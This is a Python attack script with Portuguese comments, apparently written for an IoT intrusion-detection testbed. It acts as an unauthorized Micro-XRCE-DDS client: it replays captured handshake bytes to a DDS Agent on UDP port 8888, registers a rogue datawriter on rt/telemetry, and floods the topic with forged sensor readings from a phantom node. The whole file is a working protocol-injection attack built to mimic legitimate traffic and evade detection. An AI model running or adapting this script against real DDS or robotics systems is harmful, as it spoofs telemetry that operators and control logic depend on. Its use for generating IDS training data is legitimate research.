#!/usr/bin/env python3
# Rogue publisher XRCE-DDS — ataque PROTOCOLO-SEMÂNTICO (injeção pub/sub).
# Cliente Micro-XRCE-DDS NÃO-AUTORIZADO: abre sessão no Agent (UDP 8888), cria
# participant/topic/publisher/datawriter em rt/telemetry (tipo testbed::Telemetry)
# e injeta telemetria FORJADA (node_id fantasma, valores impossíveis).
#
# Implementação PURA-PYTHON (o Orange não tem toolchain/pip): usa os BYTES REAIS
# do handshake (CREATE_CLIENT + CREATE), capturados de um nó legítimo rodando o
# MESMO firmware (host_test), trocando só o client_key e o sample. Framing idêntico
# ao dos nós reais => tráfego de injeção realista (caso difícil pro IDS).
import argparse, socket, struct, time, sys

# templates capturados do nó real (firmware v3.0.2) -> Agent
CREATE_CLIENT = bytes.fromhex("8000000000011000585243450100010fa00000018100fc03")   # 24B; client_key nos bytes 16..19
CREATE_OBJ    = bytes.fromhex("8101000001055c00000a0011010200004d0000003c6464733e3c7061727469636970616e743e3c727470733e3c6e616d653e746573746265645f6e6f64653c2f6e616d653e3c2f727470733e3c2f7061727469636970616e743e3c2f6464733e0000000001056900000b0012020200005b0000003c6464733e3c746f7069633e3c6e616d653e72742f74656c656d657472793c2f6e616d653e3c64617461547970653e746573746265643a3a54656c656d657472793c2f64617461547970653e3c2f746f7069633e3c2f6464733e00001100000001056500000c002202020000570000003c6464733e3c746f7069633e3c6e616d653e72742f636f6d6d616e643c2f6e616d653e3c64617461547970653e746573746265643a3a436f6d6d616e643c2f64617461547970653e3c2f746f7069633e3c2f6464733e00001100000001050f00000d001303020000010000000000110001059700000e001505020000890000003c6464733e3c646174615f7772697465723e3c746f7069633e3c6b696e643e4e4f5f4b45593c2f6b696e643e3c6e616d653e72742f74656c656d657472793c2f6e616d653e3c64617461547970653e746573746265643a3a54656c656d657472793c2f64617461547970653e3c2f746f7069633e3c2f646174615f7772697465723e3c2f6464733e0000130001050f00000f0014040200000100000000001100010593000010001606020000850000003c6464733e3c646174615f7265616465723e3c746f7069633e3c6b696e643e4e4f5f4b45593c2f6b696e643e3c6e616d653e72742f636f6d6d616e643c2f6e616d653e3c64617461547970653e746573746265643a3a436f6d6d616e643c2f64617461547970653e3c2f746f7069633e3c2f646174615f7265616465723e3c2f6464733e00001400")   # 668B; participant/topic/pub/writer (rt/telemetry)
OBJ_DATAWRITER = b"\x00\x15"           # objId do datawriter (do CREATE)

def write_data(seq, req, node_id, temp, hum):
    # sample = Telemetry (24B) + 8B pad (iguala o len 0x24=36 do nó real)
    sample = struct.pack("<IIQff", node_id & 0xFFFFFFFF, seq & 0xFFFFFFFF,
                         int(time.time()*1e6), temp, hum) + b"\x00"*8
    payload = struct.pack("<H", req & 0xFFFF) + OBJ_DATAWRITER + sample   # req + obj + sample
    submsg = b"\x07\x01" + struct.pack("<H", len(payload)) + payload       # WRITE_DATA
    hdr = b"\x81\x01" + struct.pack("<H", seq & 0xFFFF)                    # sess0x81 stream0x01 seqNr
    return hdr + submsg

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--agent", default="192.168.0.101"); ap.add_argument("--port", type=int, default=8888)
    ap.add_argument("--duration", type=float, default=60); ap.add_argument("--rate", type=float, default=10.0)
    ap.add_argument("--node-id", type=int, default=255)   # node_id fantasma
    ap.add_argument("--key", default="a00000ff")           # client_key rogue (hex, 4B)
    a = ap.parse_args()
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(0.05)
    dst = (a.agent, a.port)
    # 1) CREATE_CLIENT com client_key rogue
    cc = bytearray(CREATE_CLIENT); cc[16:20] = bytes.fromhex(a.key)
    s.sendto(bytes(cc), dst); time.sleep(0.2)
    try: s.recvfrom(2048)  # drena STATUS_AGENT
    except Exception: pass
    # 2) CREATE participant/topic/publisher/datawriter (rt/telemetry) — seq 0
    s.sendto(CREATE_OBJ, dst); time.sleep(0.3)
    try:
        while True: s.recvfrom(2048)  # drena STATUS
    except Exception: pass
    # 3) WRITE_DATA forjado (seq 1,2,3... no stream reliable 0x01)
    end = time.time() + max(a.duration,1); period = 1.0/a.rate if a.rate>0 else 0.1
    seq = 1; n = 0
    while time.time() < end:
        s.sendto(write_data(seq, seq, a.node_id, 999.9, -50.0), dst)
        seq += 1; n += 1
        try:
            while True: s.recvfrom(2048)
        except Exception: pass
        time.sleep(period)
    s.close()
    print("rogue_xrce: %d WRITE_DATA forjados em rt/telemetry (node_id=%d)" % (n, a.node_id))

if __name__ == "__main__":
    main()
